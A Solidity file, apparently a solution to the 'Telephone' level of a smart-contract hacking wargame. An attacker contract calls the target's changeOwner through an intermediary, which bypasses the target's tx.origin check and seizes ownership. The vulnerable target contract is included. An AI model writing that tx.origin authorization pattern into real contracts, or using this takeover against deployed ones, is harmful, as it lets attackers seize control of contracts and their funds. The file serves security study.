// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// Hack 
contract TelephoneHack {
    constructor (address _target) {
        Telephone(_target).changeOwner(msg.sender);

    }
}
// 0x4C16013928a22329A0Cc3D79963A8468313D94e7

contract Telephone {
    address public owner;

    constructor() {
        owner = msg.sender;
    }

    function changeOwner(address _owner) public {
        if (tx.origin != msg.sender) {
            owner = _owner;
        }
    }
}

